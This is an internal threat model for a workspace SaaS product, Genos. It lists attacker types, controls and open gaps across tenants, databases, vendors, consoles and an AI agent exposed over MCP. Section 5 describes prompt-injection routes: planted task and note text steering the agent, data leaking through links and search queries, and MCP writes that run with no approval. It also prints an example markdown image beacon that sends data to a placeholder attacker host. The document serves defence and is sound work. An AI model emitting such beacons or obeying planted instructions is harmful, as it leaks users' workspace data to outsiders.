# Threat model

What could go wrong in Genos, what stops it today, and what is still open.
Written for MIP-729 on 2026-11-01, from the code on `main` of each repo and
the docs and Genos tasks cited in each row. It describes the state of the
milestone MIP-617 (*Data Encryption & Security Hardening*) on that date.

**How to read it.** "Stops it today" names the control: a code module, a doc,
or a MIP task. Task status is as Genos showed it on 2026-11-01. Re-check it
before relying on a row. A row that says **Open** is a gap, not a plan. Where
a fact could not be verified from code or docs it says `TBD` and what would
verify it. Names only, never values: no secret appears in this file.

Companion docs: [`ASSET_INVENTORY.md`](ASSET_INVENTORY.md) (what exists),
[`THIRD_PARTY_REVIEW.md`](THIRD_PARTY_REVIEW.md) (what each processor
receives), [`INCIDENT_RESPONSE.md`](INCIDENT_RESPONSE.md) (what to do when it
happens).

---

## 1. The headline

**The Railway layer is the one place where the milestone's goal is not met.**
The goal is that a breach of any single layer cannot become a bulk leak. The
Railway project is a single layer that holds nearly everything:

- Railway disclosed on 2026-10-21 that "an unauthorized third party may have
  accessed encrypted environment variables and, for some of them, obtained the
  decrypted contents", and recommended rolling all of them (quoted in MIP-791).
  Railway cannot say which variables were read.
- Every Railway project member can read every variable
  ([`SECRETS_INVENTORY.md`](SECRETS_INVENTORY.md) and the closeout runbook say
  so). That is by design of the console, not something the code can fix.
- The variables include `JWT_SECRET_KEY` (forge a session for any user),
  `FIELD_ENCRYPTION_KEYS` and `BLIND_INDEX_KEYS` (decrypt PII from any dump),
  `DATABASE_URL`, `STRIPE_SECRET_KEY`, and every LLM and vendor key.
- **No rotation is recorded since the disclosure.** Every row in
  `SECRETS_INVENTORY.md` is `Unknown` or `Never`. The ordered rotation path is
  MIP-791 and `MIP-617_CLOSEOUT.md` §4 (that file lands with docs #137; until
  then it is only on the `MIP-617-closeout` branch).

Until Tiers A to D of that rotation are done, treat every secret as known to
an attacker, and read the rest of this file as "what still stands in the way
**after** the secrets are gone". Rotation is a one-off. The structural
mitigation is sealing the new variables in the Railway dashboard (closeout §4),
which stops members and the CLI reading them back.

Everything below this section assumes the secrets are intact.

---

## 2. Who attacks, and from where

| Actor | Starts with | Main worry |
| --- | --- | --- |
| Anonymous internet | Nothing | Unauthenticated endpoints, SSRF, credential stuffing, scraping, cost abuse of the demo sign-in |
| Signed-in user in tenant A | A normal account | Reading or changing tenant B's data by id (the IDOR class) |
| Member of a tenant, hostile or compromised | A normal account in the victim tenant | Everything their role can reach, plus **planting content the AI will read** |
| Former member | A stale session, API key or open socket | Access that outlives membership |
| Holder of a leaked API key (`gnos_…`) | One key | Whatever the key's scope and team allow |
| Anyone who can write content the agent reads | A task, note, chat message, title, name, calendar invite | Prompt injection: data exfiltration or writes through the agent or MCP |
| Someone with a console login | Railway, GitHub, Stripe, Resend, a vendor, DNS or the email account | Reads or changes everything behind that console |
| Anyone with the source | `genos-api` and `genos-frontend` are **public** on GitHub; sockets, collab, platform and docs are private | Finds bugs by reading. Nothing in the code may rely on obscurity |

`gh repo list genos-tech` showed that visibility on 2026-11-01.

---

## 3. Tenants

**Model.** A tenant is a team (`TeamMaster`). Projects, channels, note
folders and tasks hang off it. A user can be in several teams. Cross-team
sharing lends one chat, project or note folder to another organisation
([`CROSS_TEAM_SHARING.md`](CROSS_TEAM_SHARING.md)). There is no team
middleware and no team header: `team_id` is a client-supplied parameter, and
every authorisation decision is inline in the view, through the helpers in
`origin/views/utils/scope_guards.py` ([`ACL_AUDIT.md`](ACL_AUDIT.md)).
That is why the controls below are mostly tests and a CI guard.

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Read or change another tenant's data by id | 208-endpoint audit, all rows closed or refuted ([`ACL_AUDIT.md`](ACL_AUDIT.md)). The second audit's holes (task sub-resources, favorites, collab, sockets, existence oracles) are closed (MIP-711 to MIP-715, MIP-838). **CI guard** `origin/tests/test_route_access.py` fails a routed view with no declared access check (MIP-716) | The guard proves a check is *reachable*, not that it is applied to the right id. Each endpoint's cross-tenant test carries that. The **black-box two-account check** through UI, REST, sockets and MCP has not been run (MIP-774, left open) |
| Escalate through a cross-team share or guest role | Invariants in [`CROSS_TEAM_SHARING.md`](CROSS_TEAM_SHARING.md); membership removal cascades to shared objects (`origin/services/team_membership.py`, `remove_team_member`) | Not re-audited since the share model last changed. `TBD`: the MIP-774 black-box check should include a guest |
| Keep access after being removed | Team keys die with the membership (`revoke_team_api_keys`, MIP-718). The collab server re-asks Django every 60 s per open connection, forwarding the user's token (`genos-collab/access.js`). Search ACLs refresh on membership change (MIP-722). Sockets rooms and presence profiles are server-derived (MIP-715) | **Personal** API keys survive leaving a team by design (they span every team the owner is in; the owner's ACL narrows them). Access tokens live 24 h and survive logout (see the sessions row) |
| Take over an account | Password reset evicts other sessions and refuses OAuth-only accounts (api #207, [`AUTH_SECURITY_PLAN.md`](AUTH_SECURITY_PLAN.md) §3.1, §3.4). Since 2026-11-14 it also ends every connected AI app and revokes every API key of the member (api #823, `origin/services/credential_revocation.py`; [`MCP_OAUTH.md`](MCP_OAUTH.md) section 6), so a stolen app connection or key does not survive the reset. Profile update can no longer change email or staff fields (MIP-742). Project system users no longer have a guessable password (MIP-743). Sign-in, signup and reset are throttled per IP, and sign-in refuses while Redis is down (MIP-724) | **No second factor for users.** Deliberately out of scope for MIP-617; it belongs to a later auth milestone ([`AUTH_SECURITY_PLAN.md`](AUTH_SECURITY_PLAN.md) §4) |
| Steal a session | Access token in memory; refresh token in an HttpOnly cookie; CORS is an explicit origin list; HSTS; tokens bound to the password hash (`CHECK_REVOKE_TOKEN`, `apis/settings.py`) | Access tokens last **24 h** and logout does not revoke them, because the frontend has no proactive refresh (comment in `apis/settings.py`, `AUTH_SECURITY_PLAN.md` §3.2). Deferred out of MIP-617 on purpose. MIP-766: the token blacklist rows still hold the email claim |
| Run script in a victim's browser (XSS) | Strict CSP on the frontend (`frame-ancestors 'none'`, `object-src 'none'`, `form-action 'self'`; checked in MIP-774's passive pass). CodeQL on genos-api and genos-frontend. A live `javascript:` task link was fixed (MIP-821). SVG emoji are served as attachments (`origin/views/common/media_views.py`) | CSP `img-src` allows any `https:` origin (MIP-734, Pending). CodeQL alerts needing a decision are MIP-822 (Pending). genos-sockets has no CodeQL |
| Upload something hostile | Type allowlist and content sniffing on every upload (MIP-726). Absolute 200 MiB ceiling plus per-tier limits (`origin/views/utils/upload_limits.py`) | No malware scanning is described in any doc |
| Make the server fetch an internal URL (SSRF) | The unauthenticated page-title fetch was fixed (MIP-717). Outbound webhook URLs are checked and resolved once before the request (`origin/services/outbound_url.py`, `webhook_delivery.py`, MIP-819) | The GIF proxy and the GitHub and Google calls go to fixed hosts. No other user-supplied fetch was found in `requests.`/`httpx.` calls on 2026-11-01; re-grep after adding a feature |
| Abuse volume (scraping, cost) | Per-user, per-IP and per-feature throttles (`THROTTLE_*` in [`RAILWAY_DEPLOY.md`](RAILWAY_DEPLOY.md) §4.6.7, MIP-724); caps on bulk reads (MIP-724); AI credit engine and `AI_AGENT_KILL_SWITCH` | The anonymous demo sign-in (`DemoSignInView`) creates a user and seeded data; it has its own throttle and a daily cleanup cron. `TBD`: whether a demo user's agent usage is capped as tightly as a paid one (not checked) |
| Mass sign-in or enumeration via email | Email is looked up through a blind index; reset always answers 200; `email_not_verified` is shown only after a correct password (`AUTH_SECURITY_PLAN.md` §2.2) | People search still returns email to signed-in team members (MIP-769, Pending, the decision is recorded in the closeout §8) |

---

## 4. Data stores

All four stores sit on Railway's private network (`*.railway.internal`).
Production runs only on Railway. GCP is paused as of 2026-11-01 and is
mentioned only in §9.

### 4.1 Postgres

Holds everything durable, including every collaborative document
(`yjs_documents`) ([`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §1).

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Reach it from the internet | Public TCP proxy **deleted** 2026-11-01 (closeout state table). Services use the private URL | None known. Re-check after any `railway connect` use ([`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §5) |
| Sniff or downgrade the connection | The api forces `sslmode=require`; the server has `ssl=on`, TLS 1.2 minimum (checked 2026-11-01); collab defaults to `PG_SSLMODE=require` ([`RAILWAY_DEPLOY.md`](RAILWAY_DEPLOY.md) §3.1) | None known |
| Read a dump or a stolen volume | PII columns are Fernet-encrypted: user email, location, bio, and the connected-account, team, invite and suppressed-address emails (MIP-619). OAuth tokens, webhook signing secrets and push keys too (MIP-618). Email lookup goes through an HMAC blind index. Audit-log labels are masked (MIP-765). API keys are SHA-256 hashes | **Message, task, note and comment content is plaintext in Postgres.** It has to be, because search and the agent read it. A dump leaks all of it. Encryption at rest for Railway's volumes and backups is unconfirmed (MIP-756, Pending). Per-tenant keys and BYOK are research only (MIP-623) |
| Decrypt the PII after getting a dump | Keys live in Railway variables only | The keys are in the layer §1 says is suspect. The keys are not yet escrowed offline (MIP-773, Blocked), so losing them also loses every user |
| Lose or destroy the data | Restore procedure rehearsed 2026-10-19 on a copy of the dev database ([`BACKUP_RESTORE.md`](BACKUP_RESTORE.md)) | **No backup outside Railway.** Railway's own backups: on/off, schedule and retention are `TBD` (dashboard facts, MIP-756). No timed restore from an off-Railway copy (MIP-773) |
| Keep data forever | Retention policies exist (`retention_purge`, MIP-728) and account deletion soft-deletes and anonymises (`origin/services/account_deletion.py`) | Every retention period defaults to **keep forever** until someone sets `RETENTION_*_DAYS`, and the `retention-purge` cron is declared in `railway-retention-purge.toml` but not in `.railway/railway.ts`; the closeout (§8) treats the service as not yet created, and whether it exists on Railway is `TBD (operator)` (MIP-812, Pending). Yjs documents are not purged (MIP-812) |
| Tamper with the audit trail | `SecurityEvent` is append-only (`AppendOnlyError`); kept 365 days by default (`SECURITY_EVENT_RETENTION_DAYS`) | Changes an operator makes in a Django shell (`update(is_active=False)`, `revoke()`) go through `.update()` or model methods that write no `SecurityEvent` row. Since MIP-2260 production records that a command, shell or inline script ran (§7), not what it changed. `operator_cutoff` (MIP-865) still writes the richer rows. Whoever has the shell can also switch the audit off (unset `RAILWAY_ENVIRONMENT` for one process) or edit the table with `psql` |

### 4.2 Redis

Read caches (up to 1 h), throttle counters (2 days), presence
([`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §1).

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Reach it, or read cached API responses | Proxy deleted 2026-11-01; `REDIS_URL` on backend-django is the private reference; the api refuses a plain `redis://` URL to a public host (MIP-621) | Caches can hold copies of tenant data for up to an hour. Redis encryption at rest: `TBD` (Railway) |
| Take Redis down to switch throttles off | Sign-in **refuses** while Redis is down (MIP-724) | The public-API rate limit and the MCP plan gate **fail open** on a Redis outage (`MCP_SERVER.md` §5.3, §6). The 5xx-burst alert cannot fire in that case ([`ALERTS.md`](ALERTS.md), *Server errors*) |

### 4.3 OpenSearch

The search index and the agent's retrieval store. Derived from Postgres.
Content is **plaintext** in it, by design (MIP-617 *Risks*).

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Reach it from the internet, or without a login | Auth and TLS required, no public domain, the node refuses to boot with one (MIP-721; [`RAILWAY_DEPLOY.md`](RAILWAY_DEPLOY.md) §4.4). MIP-774 found no HTTP answer on port 9200 from outside | The TLS CA and node certificate **expire**; the date is unrecorded until `make-certs.sh` has run in production ([`SECRETS_INVENTORY.md`](SECRETS_INVENTORY.md)). `ops-alert-tick` mails 30 days before |
| Use the app login to read another tenant's content | Tenant and ACL scoping is done in the **query** the api builds, not by separate indices. Stale ACLs after a member leaves were fixed (MIP-722); deleted data is purged by hooks, tombstones and a sweep ([`../search/OPENSEARCH_SYSTEM_OVERVIEW.md`](../search/OPENSEARCH_SYSTEM_OVERVIEW.md)) | **One** login (`genos_app`) can read and write every tenant's index. Anyone holding `OPENSEARCH_APP_PASSWORD` has everything. A bug in the ACL filter is a cross-tenant leak, not a refusal |

### 4.4 Media volume

User uploads on `backend-django-volume` at `DJANGO_MEDIA_ROOT`.

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Fetch a file by guessing its path | `/media/` resolves each path to its owning object and checks that object's ACL (task, chat, note); an unmapped prefix is denied and logged. Only the avatar and emoji prefixes are public (`origin/views/common/media_views.py`) | Avatars are public by design: they are the Web Push icons |
| Upload active content | MIP-726 allowlist and sniffing; SVG emoji are safe only because they are served as attachments | Files are not encrypted by the app. Volume encryption at rest: `TBD` (MIP-756) |
| Lose the files | Copy procedure in [`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §3 | Volume backups: `TBD` (MIP-756). No copy outside Railway (MIP-773) |

### 4.5 Smaller stores

| Store | Note |
| --- | --- |
| Railway logs | Redaction of secrets and emails in log lines (`apis/log_redaction`, MIP-622). `TBD`: Railway's log retention and who can read them (any project member). Second copy: backend-django ships its redacted logs to Better Stack once Ken sets the two variables ([`LOG_ARCHIVE_AND_STATUS_PAGE.md`](LOG_ARCHIVE_AND_STATUS_PAGE.md), MIP-2261); until then there is none |
| Browser storage | The team cache in IndexedDB is wiped on sign-out (MIP-809). Phone numbers are not collected (MIP-2464), and the client strips any that an earlier build cached (MIP-768). Access token is in memory only |
| Local laptops and agent sessions | The operator's machine holds the `railway` and `gh` CLI logins, the Genos MCP key (plaintext in `~/.claude.json`; the closeout §4 says to rotate it and accept or avoid that), and local Claude Code transcripts, one of which printed the MCP key on 2026-11-01 (MIP-733). AI coding agents run with those logins. `TBD (operator)`: FileVault, screen lock, and what is kept in transcripts |

---

## 5. The AI agent and the MCP surface

**What exists.** Genos's own agent (Spotlight) reads the workspace with
tools and can propose writes, which pause on an approval card. The MCP server
(`/api/public/v1/mcp`) publishes the same tools to an outside agent (Claude
Code and similar) with an API key. There is **no approval step on MCP**: the
key's `write` scope is the consent ([`MCP_SERVER.md`](MCP_SERVER.md) §3.3).
The public REST API and outbound webhooks are the other machine surfaces
([`PUBLIC_API.md`](PUBLIC_API.md)).

**The structural risk.** Anyone who can write text that an agent later reads
holds that agent's authority. No credentials are needed, only the ability to
write a task, note, chat message, title, name or calendar invite in a place
the victim's agent will retrieve.

| Path | What stops it today | Open |
| --- | --- | --- |
| **Injected instruction in stored content** steers the agent | Workspace text is fenced in `<workspace_content>` and the prompt says fenced text is data (`origin/search_engine/agent/model_fence.py`; titles and project names MIP-735, sprint/folder names, usernames and calendar summaries MIP-801). Web results are fenced as `<web_content>`. Every MCP read starts with an "[Untrusted content…]" notice and `_meta: {"genos/untrustedContent": true}` | A fence is a **label**, not a filter ([`MCP_SERVER.md`](MCP_SERVER.md) §3.6). Still unfenced, listed in `UNFENCED_FOLLOW_UP`: calendar attendee `displayName`, and `old_value` / `new_value` in `get_task_history`. No task is filed for them. The behaviour evals for planted injections (MIP-736) exist as a harness and three cases that **have not been run against the model**, and are report-only in CI |
| **Zero-click image beacon**: the model emits `![](https://attacker/?d=…)` and the browser fetches it | No renderer of model output produces an `<img>`; an image shows as a chip naming its host. All seven renderers are covered, and a source-scan test stops a new one skipping it (MIP-723) | CSP `img-src` still allows any `https:` origin, because user images, GIPHY and avatars need it (MIP-734, Pending). That would be a second layer |
| **Exfiltration through links** | External links show "(host)" and carry `noreferrer`, in chat and in the note editor (MIP-723, MIP-737) | A link is still one click away. Only the label protects the user |
| **Exfiltration through `search_web`**: the query goes to Tavily verbatim | `origin/search_engine/agent/egress.py` refuses a query that repeats a long word run from retrieved text, or an email, URL or long id the user did not type. Prompt rule 5 forbids copied text in queries (MIP-723) | The module says what it is: a tripwire for the verbatim leak, blind to a **paraphrase**. The only other layers are the prompt rule and the tool description |
| **Injected write through the in-app agent** (phishing link in a note, wrong assignee) | Writes pause on an approval card; the card shows the host of links (MIP-723); labels on the card are resolved only for objects the caller may read (MIP-842) | The user can still approve what they do not understand. Agent-written text in notes keeps its links. An approved write can be undone, for 7 days and only while nothing has changed since, for **7 of the 37** write tools (the card says "Can't be undone" for the rest, every delete among them; MIP-889, [`AGENT_APPROVAL_EDIT_UNDO.md`](../spotlight/AGENT_APPROVAL_EDIT_UNDO.md)). Undo recalls no notification, mention or email already sent |
| **Injected write over MCP**: a coding agent reads a hostile task and then calls a write tool | A **read** key cannot write. A write key can only do what its owner can do in the UI (same `scope_guards`). `delete_calendar_event` needs a per-key `allow_destructive`, off by default (MIP-723). Task description rewrites keep the old body and the app can restore it (MIP-738, MIP-820). Writes appear in the task activity feed | Every other write tool (create/update task, comment, assign, note edits) **runs immediately with no human**. The documented mitigation is a read-scoped key. There is no single MCP off switch: `mcp_enabled` is a per-tier plan flag that fails open (`origin/search_engine/quota.py`, `get_mcp_enabled`), and the only env route to change it, `TIER_QUOTAS_JSON`, fully replaces the quota table |
| **Cross-tenant read through a tool** | Each tool checks the key user's ACL with `scope_guards`; the agent's `team_id` is server-verified (api #260); there is no second ACL path ([`MCP_SERVER.md`](MCP_SERVER.md) §3.6) | Covered by tests; not by the black-box check yet (MIP-774) |
| **Leaked API key** | Only the SHA-256 hash is stored; default expiry 90 days, maximum 365; a key authenticates under `/api/public/` and nowhere else; a team key works only while its owner is a team member; revoked or expired keys are refused on the next request; a deactivated or deleted owner kills the key (MIP-718; [`PUBLIC_API.md`](PUBLIC_API.md) §2). Keys cannot mint keys | Keys made before MIP-718 may still have no expiry. Rate limit 120/min per key fails open on a Redis outage. The refused-request burst alert counts 403s from a key or signed-in user, not 401s and not anonymous requests |
| **Spend / denial of wallet** | `THROTTLE_AGENT` (30/min), the credit ledger, `AGENT_DISABLED_TOOLS` and `AI_AGENT_KILL_SWITCH` (refuses new asks; `apis/settings.py`) | The kill switch needs a settings change and redeploy; in-flight runs finish |
| **Content leaves through channels the user set up**: webhooks, email, push | Webhook URLs are validated (SSRF rules); signing secrets are encrypted; email honours the bounce and complaint suppression list | A webhook endpoint a tenant owner sets receives chat and task payloads by design ([`PUBLIC_API.md`](PUBLIC_API.md) §5). Not a flaw, but an injected agent action that registers one would be an exfiltration channel; webhook creation is logged (`webhook.created`). `TBD`: which team role may create an endpoint (not checked) |
| **Provider-side**: what the LLM, embedding and rerank vendors keep | Business-tier APIs; see [`THIRD_PARTY_REVIEW.md`](THIRD_PARTY_REVIEW.md) | Contract terms are not recorded in this repo (`TBD (operator)`) |

---

## 6. Third-party processors

Detail, data flows and the keep-or-drop view are in
[`THIRD_PARTY_REVIEW.md`](THIRD_PARTY_REVIEW.md). The threat-model view:

| Attacker's move | What stops it today | Open |
| --- | --- | --- |
| Take over a vendor account or key and read what Genos sent | Keys live in Railway variables, each listed in [`SECRETS_INVENTORY.md`](SECRETS_INVENTORY.md) | MFA on each vendor account: `TBD (operator)` (MIP-771). **All vendor keys are unrotated** (MIP-791); some vendors may already have revoked keys Railway reported (MIP-791 comment) |
| Use a leaked key to run up cost or read the vendor-side log | Per-vendor budgets and revocation | `TBD`: whether spend caps are set on each vendor's console |
| Send a vendor more than it needs | Only the content needed per request goes to LLMs; PostHog is opt-out in Settings | The embedder receives **every indexed chunk**, the largest content flow. PostHog is on by default and identifies users with `teamName`. Stripe receives the account email. The public privacy page does not list every processor (see the review) |
| A vendor is breached | Not in Genos's control | No vendor-incident procedure beyond [`INCIDENT_RESPONSE.md`](INCIDENT_RESPONSE.md) §3 and §4 |

---

## 7. Operator and admin consoles

Consoles that can reach production: the email account behind them, Railway,
GitHub (`genos-tech`), Cloudflare (DNS), the `genosai.dev` registrar, Stripe,
Resend, each LLM and search vendor, PostHog, GIPHY, WarpStream. Full list in
[`ASSET_INVENTORY.md`](ASSET_INVENTORY.md).

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Phish or reset one console password | `TBD (operator)`. MIP-771 asks for MFA on every console and recovery codes offline | **No MFA status is recorded anywhere** in the docs. Genos shows MIP-771 as Closed, but its only comment is the 2026-10-24 note that it was pulled forward; the per-account result (MFA type, members, date) the task asks for is not on it |
| Use Railway to read or change anything | Member list reviewed (`TBD (operator)`); Railway revoked all its access tokens itself after the incident (MIP-791 comment); no repo's CI holds a Railway token | Every member reads every variable. Railway has no read-only role that hides variables (`TBD`: confirm what the plan offers). Sealing variables is the mitigation |
| Merge a malicious change | Blocking `gitleaks` scan on every repo; `pip-audit` and `npm audit` blocking (MIP-750, MIP-751); Dependabot (MIP-753 Pending); CodeQL on api and frontend | The `genos-branch-rule` ruleset is **active** on genos-api and genos-frontend and requires `gitleaks (required)`, the audit job and the test job ([`ASSET_INVENTORY.md`](ASSET_INVENTORY.md) §4); the private repos have no ruleset (not available on the plan). Rotating the old keys is still MIP-733 (Pending). Dependabot security updates, secret scanning and push protection on the two public repos are console steps. genos-frontend's `uptime` workflow logs are public |
| Use the Django admin | **Disabled** in `apis/urls.py` (`admin/` is commented out; MIP-774 confirmed a 404) | Every operator action is therefore a `railway ssh` command. Each one is recorded as an `ops.command` or `ops.shell_opened`/`closed` security event: `manage.py` commands, `shell`, and `python -c` / piped / script runs that load Django, with redacted arguments and never the code; anything off the allowlist also emails an alert ([`ALERTS.md`](ALERTS.md), MIP-2260). **Not recorded:** what is typed inside a shell, a process that never loads Django (`psql`, `railway connect`), and an operator who deliberately switches the audit off (§4.1) |
| Find old secrets in git history | Literals removed from the tree (MIP-720); `.gitleaksignore` entries only after revocation | Three WarpStream account keys and an agent key sit in `genos-platform` history since 2025-07 and are **not yet revoked** (MIP-733, Pending) |
| Operator laptop or an agent session is compromised | Production actions need Ken's go-ahead; the MCP key is scoped to the owner's ACL | The machine holds live CLI logins to Railway and GitHub, so a compromise of it is a compromise of both (§4.5). MFA and device protections `TBD (operator)` |
| One person, one point of failure | None. The team is effectively one operator ([`INCIDENT_RESPONSE.md`](INCIDENT_RESPONSE.md) §1) | No second person can rotate, restore or take Genos offline if Ken is unreachable. No break-glass copy of recovery codes is documented |

---

## 8. Edge, real-time services and availability

| Topic | State | Open |
| --- | --- | --- |
| TLS | TLS 1.0 and 1.1 refused, 1.2 and 1.3 accepted on all four public hosts; certificates valid to Dec 16 and Dec 26 (closeout, 2026-11-01). HSTS `max-age=31536000; includeSubDomains`, no `preload` ([`EDGE_TLS_POLICY.md`](EDGE_TLS_POLICY.md)) | Certificates are monitored by the `uptime` workflow |
| Cloudflare proxy / WAF | **Not in front of any host** (no `cf-ray`; the edge is Railway's). Decision recorded as "leave it off for now, revisit before launch" (closeout §5, MIP-754); **2026-11-24 (MIP-2235, D3): free plan in front of the apex and api, steps in [`CLOUDFLARE_EDGE_RUNBOOK.md`](CLOUDFLARE_EDGE_RUNBOOK.md), not yet flipped** | No WAF and no edge DDoS absorption. The `*.up.railway.app` collab domain is reachable directly (it bypasses nothing today) |
| Sockets (`genos-sockets`) | Never verifies a token itself; forwards the client's bearer to the api for every event; refuses to boot with a wildcard CORS entry | MIP-856 (Low): `app.genosai.dev` sets `chat_app_cookie` with `HttpOnly` but no `Secure` or `SameSite`; nothing in current source sets it. It carries no data |
| Collab (`genos-collab`) | Verifies the JWT, then asks the api per document; fails closed; viewers read-only; re-check every 60 s; internal body push signed with its own `COLLAB_INTERNAL_SECRET` (MIP-621, MIP-714) | Collab shares `JWT_SECRET` with the api, so it can mint tokens as well as verify them ([`AUTH_SECURITY_PLAN.md`](AUTH_SECURITY_PLAN.md) §3.3; asymmetric signing not done) |
| Fail-closed config | A missing secret stops a service booting (`RAILWAY_DEPLOY.md` §3.1, MIP-719); `DJANGO_DEBUG` is off unless exactly `true` | Optional features that are unset are skipped silently by design |
| Availability and recovery | Alerts by email (`ops-alert-tick`) plus the outside `uptime` probe ([`ALERTS.md`](ALERTS.md)); rollback by redeploy ([`ROLLBACK.md`](ROLLBACK.md)) | **No maintenance page. A public status page with e-mail subscribers is designed (Better Stack, [`LOG_ARCHIVE_AND_STATUS_PAGE.md`](LOG_ARCHIVE_AND_STATUS_PAGE.md) §4, MIP-2261) but does not exist until Ken creates it.** Railway outage means Genos is down and only the GitHub probe knows. See [`INCIDENT_RESPONSE.md`](INCIDENT_RESPONSE.md) §6 |
| Domain | `genosai.dev` registered 2026-05-20 at Cloudflare Registrar, expires 2027-05-20; the probe alerts 30 days before | Registrar MFA and lock: `TBD (operator)` |

---

## 9. A note on GCP

GCP is paused as of 2026-11-01 and is not production. Two things still touch
it, so it is not irrelevant to this model: the Vertex service account that
`GEMINI_SA_BASE64` authenticates as, if production's LLM or embedder uses
Vertex (`TBD (operator)`: read the variable names, see
[`THIRD_PARTY_REVIEW.md`](THIRD_PARTY_REVIEW.md)), and the AI-cost-report
bucket the three `ai-cost-dashboard-*` crons upload to
([`ENVIRONMENTS.md`](ENVIRONMENTS.md)). The old service-account key file must
be **disabled** in GCP even though it was deleted from disk (closeout §4,
MIP-733).

---

## 10. Open items at a glance

Ordered by how much each one would matter in a real incident. IDs are Genos
tasks.

| # | Gap | Task | Needs |
| --- | --- | --- | --- |
| 1 | Railway disclosure: nothing rotated; all secrets suspect | MIP-791, MIP-733 | Operator |
| 2 | MFA on every console not recorded | MIP-771 | Operator |
| 3 | No backup outside Railway; Railway backups and encryption at rest unconfirmed; keys not escrowed | MIP-773, MIP-756 | Operator decision (location) |
| 4 | Black-box cross-tenant check and external pen test not done | MIP-774, MIP-729 | Operator (book) |
| 5 | MCP write tools run without approval. The off switch (`PUBLIC_API_DISABLED`, `MCP_DISABLED`) is in genos-api #464 | MIP-865 (switch); none (approval) | Code, product decision |
| 6 | Content is plaintext in Postgres and OpenSearch; one OpenSearch login spans tenants | MIP-623 (research) | Accepted by scope |
| 7 | CSP `img-src` allows any `https:` | MIP-734 | Operator go-ahead (read-only query) |
| 8 | Retention periods unset (every period is "forever"); the cron's existence is unconfirmed | MIP-812 | Operator (numbers) |
| 9 | Unfenced agent fields (`displayName`, `old_value`, `new_value`) | (none filed) | Code |
| 10 | The operator audit records that something ran, not what: shell content, `psql` and a deliberately disabled audit leave no row | MIP-2260 (done); an off-box log of the shell itself is not planned | Residual |
| 11 | No maintenance page, tenant suspend, status page or broadcast. Tenant suspend is deliberately not built: team access is checked in about 130 places, so it needs a flag plus a sweep test over every route | MIP-865 part 2 (deferred) | Code, product |
| 12 | Access tokens live 24 h and survive logout | Deferred, out of MIP-617 | Later auth milestone |
| 13 | No user 2FA / SSO | Out of MIP-617 | Later auth milestone |

---

## 11. Not modelled

Sign-in methods for Genos users (2FA, SSO, passkeys), BYOK implementation, and
client-side end-to-end encryption are out of scope for MIP-617. The GCP
Terraform environment and the Cloud Run deploy path are not production.
